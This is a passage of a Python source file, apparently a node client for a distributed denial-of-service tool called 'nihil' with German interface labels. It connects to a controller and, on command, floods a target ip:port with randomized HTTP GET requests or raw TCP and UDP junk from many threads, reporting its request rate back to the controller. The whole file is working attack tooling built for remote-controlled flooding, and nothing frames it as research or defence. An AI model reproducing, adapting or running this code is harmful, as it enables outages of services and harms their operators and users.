⠀⠀⠀⠀⠀⠀⠀⠈⠛⠛⣿⣽⣭⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣳⣶⣦⣤⡤⠄⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣮⣷⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣿⣿⣿⡟⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⢀⣐⣶⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣟⣛⣛⣟⣻⣯⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣟⣻⣹⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣠⣿⣿⣿⣿⠁⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⢀⣀⣙⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣾⣿⣏⣛⡂⠀⢸⡶⡿⣟⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⢶⣓⣻⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣤⣾⣿⣿⣿⡿⠁⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠈⠩⢭⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣶⣶⡦⠄⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣻⣿⣿⡿⢿⣿⠀⠀⠀⠀⠙⠳⣶⣶⣶⣾⣿⣿⣿⣿⡿⠟⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⢀⡄⠐⢄⣨⠉⠛⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⠖⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣹⣿⣿⣿⣷⣾⣿⠀⠀⠀⠀⠀⠀⠉⠙⠛⠛⠟⠛⠛⠉⠁⠀⠀⡀⠐⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠳⠼⣆⠈⢃⣠⣄⣼⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⠋⢉⣡⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⢿⣿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣀⠀⠀⠀⠀⠀⠀⣀⣀⣲⣤⣤⡠⠤⠤⡤⠮⠄⠐⠢⠤⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠈⢆⡾⢱⡿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠿⠛⠉⣠⣶⣿⣿⣿⣿⣿⣿⣿⣿⠯⠅⠓⠒⠓⢢⠖⣣⢞⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣟⣯⢿⣿⣿⣿⣷⣤⣀⣤⣤⣯⣬⣭⣿⣿⣿⣾⣯⣿⣿⣿⣲⣘⡒⣤⡀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⣀⣭⣷⣾⣿⣿⣿⣿⣿⣿⣿⣿⢿⠃⣠⣾⣿⣿⣿⣿⣿⠭⠛⠛⢿⠇⠀⠀⠀⠀⠀⠀⠉⠀⡉⠭⣙⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣿⣿⣿⣿⣿⣿⣿⣿⠿⠓⠰⠔⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⢀⡩⠽⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣾⣿⣿⣿⣿⣿⣟⢲⣖⠒⢤⠄⢠⠀⢠⢤⠀⡄⢀⡀⠐⡑⢉⣋⡙⢻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⣿⣧⣤⣖⡤⠤⠒⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠭⣵⠾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣭⡙⠯⠀⠮⠤⠎⡀⠯⠁⠸⠁⠼⠀⠜⢇⣨⣷⣛⣻⣻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⡷⡶⠯⠏⠉⠑⣢⠤⠆⠀⠀
⠀⠀⠀⠀⠐⠒⠚⠙⢉⣯⣭⣷⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡾⣵⣲⠯⠁⡆⡠⠃⡴⠀⠀⢠⠞⣆⠴⠒⡰⠀⠚⣭⣛⣻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣽⣿⠷⠒⠢⠬⣉⠁⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠴⠶⠾⠾⠿⠿⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⣽⡿⣽⣽⢾⡿⢧⠭⠤⠤⠭⠤⠤⠭⠩⠈⠉⠁⠓⠂⠉⠻⠟⠻⠛⠿⠿⠿⠿⠿⠿⠿⠿⢿⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣟⣛⠉⠭⠽⠭⢭⣥⠤⡤⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠀⠀⠀⠀⠉⠉⠋⠉⠉⠉⠀⠀⠀⠀⠀⠀⠀⠈⠉⠛⠛⠛⠛⠉⠀⠈⠉⠉⠉⠉⠉⠉⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
"""

NIHIL = r"""
.S_sSSs     .S   .S    S.    .S  S.
.SS~YS%%b   .SS  .SS    SS.  .SS  SS.
S%S   `S%b  S%S  S%S    S%S  S%S  S%S
S%S    S%S  S%S  S%S    S%S  S%S  S%S
S%S    S&S  S&S  S%S SSSS%S  S&S  S&S
S&S    S&S  S&S  S&S  SSS&S  S&S  S&S
S&S    S&S  S&S  S&S    S&S  S&S  S&S
S&S    S&S  S&S  S&S    S&S  S&S  S&S
S*S    S*S  S*S  S*S    S*S  S*S  S*b
S*S    S*S  S*S  S*S    S*S  S*S  S*S.
S*S    S*S  S*S  S*S    S*S  S*S   SSSbs
S*S    SSS  S*S  SSS    S*S  S*S    YSSP
SP          SP          SP   SP
Y           Y           Y    Y
"""


def human(n):
    for u in ("", "k", "M", "G"):
        if n < 1000:
            return f"{n:.0f}{u}"
        n /= 1000.0
    return f"{n:.0f}T"


def glow(text, col=W):
    print(DIM + " " + text + RST)
    print("\033[1A\r" + B + col + text + RST, flush=True)


def beam():
    glow("━" * min(shutil.get_terminal_size((70, 40)).columns - 2, 118))


def log(tag, msg, col=WD):
    print(f"{GR}{time.strftime('%H:%M:%S')}{RST} {DIM}│{RST} {R}{tag:<10}{RST} {col}{msg}{RST}", flush=True)


def screen(title):
    os.system("clear")
    cols = shutil.get_terminal_size((70, 40)).columns
    if cols >= 110:
        print(R + BANNER + RST)
        print()
    for l in NIHIL.splitlines():
        glow(l)
    print()
    beam()
    print(f"{R}{B}▌{RST} {W}{B}{title.upper()}{RST}")
    beam()
    print()


def local_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except Exception:
        return "?"
    finally:
        s.close()


class Engine:
    LINES = 5

    def __init__(self, cfg, emit):
        self.cfg = cfg
        self.emit = emit
        self.stop_ev = threading.Event()
        self.lock = threading.Lock()
        self.hits = 0
        self.byts = 0
        self.ok = 0
        self.err = 0
        self.active = 0
        self.pps = 0
        self.bw = 0
        self.drawn = False
        self.t0 = time.time()
        self.local = local_ip()
        self.host = cfg["host"]
        self.ip = cfg["ip"]
        self.port = int(cfg["port"])
        self.path = cfg.get("path") or "/"
        self.mode = cfg.get("mode", "http")
        self.tls = bool(cfg.get("tls"))
        self.dur = int(cfg.get("duration") or 0)
        self.ctx = ssl._create_unverified_context() if self.tls else None
        self.pay = os.urandom(1024)

    def _ok(self, n):
        with self.lock:
            self.hits += 1
            self.byts += n
            self.ok += 1

    def _fail(self):
        with self.lock:
            self.hits += 1
            self.err += 1

    def _open(self):
        with self.lock:
            self.active += 1

    def _close(self):
        with self.lock:
            self.active -= 1

    def _draw(self, el):
        with self.lock:
            ok, err, active, hits, byts = self.ok, self.err, self.active, self.hits, self.byts
        tot = ok + err
        rate = (ok * 100 // tot) if tot else 100
        pct = min(100, int(el * 100 / self.dur)) if self.dur else 0
        width = max(10, min(30, shutil.get_terminal_size((60, 20)).columns - 26))
        bar = "█" * int(width * pct / 100) + "░" * (width - int(width * pct / 100))
        lines = [
            f" {R}target{RST}  {W}{self.host}{RST} {DIM}→{RST} {W}{self.ip}:{self.port}{RST} "
            f"{DIM}·{RST} {W}{self.mode}{RST} {DIM}·{RST} {W}{self.cfg.get('threads')} thr{RST}",
            f" {R}node{RST}    {W}{self.local}{RST} {DIM}·{RST} {W}{el}s{RST} "
            f"{DIM}·{RST} {W}{max(0, self.dur - el)}s left{RST}",
            f" {R}{el:>4}s{RST} {DIM}│{RST} {R}{bar}{RST} {W}{pct}%{RST}",
            f" {W}{human(self.pps)} req/s{RST} {DIM}·{RST} {W}{human(self.bw)}B/s{RST} "
            f"{DIM}·{RST} {W}{human(hits)} hits{RST} {DIM}·{RST} {W}{human(byts)}B{RST}",
            f" {W}{active} conns{RST} {DIM}·{RST} {W}{err} err{RST} {DIM}·{RST} {W}{rate}% ok{RST}",
        ]
        if self.drawn:
            print(f"\033[{self.LINES}A", end="")
        for l in lines:
            print("\r\033[K" + l, flush=True)
        self.drawn = True

    def _http(self):
        while not self.stop_ev.is_set():
            s = None
            self._open()
            try:
                s = socket.socket()
                s.settimeout(4)
                s.connect((self.ip, self.port))
                if self.tls:
                    s = self.ctx.wrap_socket(s, server_hostname=self.host)
                req = (f"GET {self.path}{'&' if '?' in self.path else '?'}{random.randint(0, 99999999)} HTTP/1.1\r\n"
                       f"Host: {self.host}\r\nUser-Agent: {random.choice(UA)}\r\n"
                       "Accept: */*\r\nAccept-Encoding: gzip, deflate\r\n"
                       "Cache-Control: no-cache\r\nConnection: close\r\n\r\n")
                s.sendall(req.encode())
                try:
                    s.recv(2048)
                except Exception:
                    pass
                self._ok(len(req))
            except Exception:
                self._fail()
            finally:
                self._close()
                if s:
                    try:
                        s.close()
                    except Exception:
                        pass

    def _tcp(self):
        while not self.stop_ev.is_set():
            s = None
            self._open()
            try:
                s = socket.socket()
                s.settimeout(4)
                s.connect((self.ip, self.port))
                s.sendall(self.pay)
                self._ok(len(self.pay))
            except Exception:
                self._fail()
            finally:
                self._close()
                if s:
                    try:
                        s.close()
                    except Exception:
                        pass

    def _udp(self):
        while not self.stop_ev.is_set():
            s = None
            self._open()
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.settimeout(2)
                s.sendto(self.pay, (self.ip, self.port))
                self._ok(len(self.pay))
            except Exception:
                self._fail()
            finally:
                self._close()
                if s:
                    try:
                        s.close()
                    except Exception:
                        pass

    def _reporter(self):
        lh = lb = 0
        while not self.stop_ev.is_set():
            time.sleep(1)
            with self.lock:
                h, b = self.hits, self.byts
            self.pps = h - lh
            self.bw = b - lb
            self.emit({"t": "stats", "pps": self.pps, "bw": self.bw})
            lh, lb = h, b
            if not self.stop_ev.is_set():
                self._draw(int(time.time() - self.t0))

    def _watchdog(self):
        time.sleep(self.dur)
        self.stop()

    def start(self):
        fn = {"http": self._http, "tcp": self._tcp, "udp": self._udp}.get(self.mode, self._http)
        for _ in range(int(self.cfg.get("threads", 64))):
            threading.Thread(target=fn, daemon=True).start()
        threading.Thread(target=self._reporter, daemon=True).start()
        if self.dur:
            threading.Thread(target=self._watchdog, daemon=True).start()

    def stop(self):
        if self.stop_ev.is_set():
            return
        self.stop_ev.set()
        with self.lock:
            h, b, ok, err = self.hits, self.byts, self.ok, self.err
        time.sleep(0.25)
        if self.drawn:
            print(f"\033[{self.LINES}A", end="")
            for _ in range(self.LINES):
                print("\r\033[K")
            print(f"\033[{self.LINES}A", end="")
        log("done", f"{h} hits · {b/1048576:.1f} MB · {ok} ok · {err} err", W)


async def main():
    host = sys.argv[1] if len(sys.argv) > 1 else input("controller ip › ").strip()
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 5555

    screen("node")
    while True:
        try:
            reader, writer = await asyncio.open_connection(host, port)
            break
        except OSError as e:
            print(f" {RD}{e}{RST}")
            await asyncio.sleep(2)

    loop = asyncio.get_running_loop()
    q = asyncio.Queue()

    def emit(obj):
        loop.call_soon_threadsafe(q.put_nowait, obj)

    async def sender():
        while True:
            obj = await q.get()
            try:
                writer.write((json.dumps(obj) + "\n").encode())
                await writer.drain()
            except Exception:
                return

    st = asyncio.create_task(sender())
    engine = None

    screen("node")
    print(f" {R}ctl{RST}  {W}{host}:{port}{RST}")
    emit({"t": "hello"})
    log("node", "bereit", W)

    try:
        while True:
            raw = await reader.readline()
            if not raw:
                log("node", "controller getrennt", RD)
                break
            m = json.loads(raw)
            if m["t"] == "attack":
                screen("angriff")
                beam()
                log("node", f"{m['mode']} → {m['ip']}:{m['port']}", W)
                beam()
                print()
                engine = Engine(m, emit)
                engine.start()
            elif m["t"] == "stop" and engine:
                engine.stop()
                engine = None
    except KeyboardInterrupt:
        pass
    finally:
        if engine:
            engine.stop()
        st.cancel()
        try:
            writer.close()
        except Exception:
            pass


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        os.system("clear")
        print(R + "  nihil · beendet" + RST)
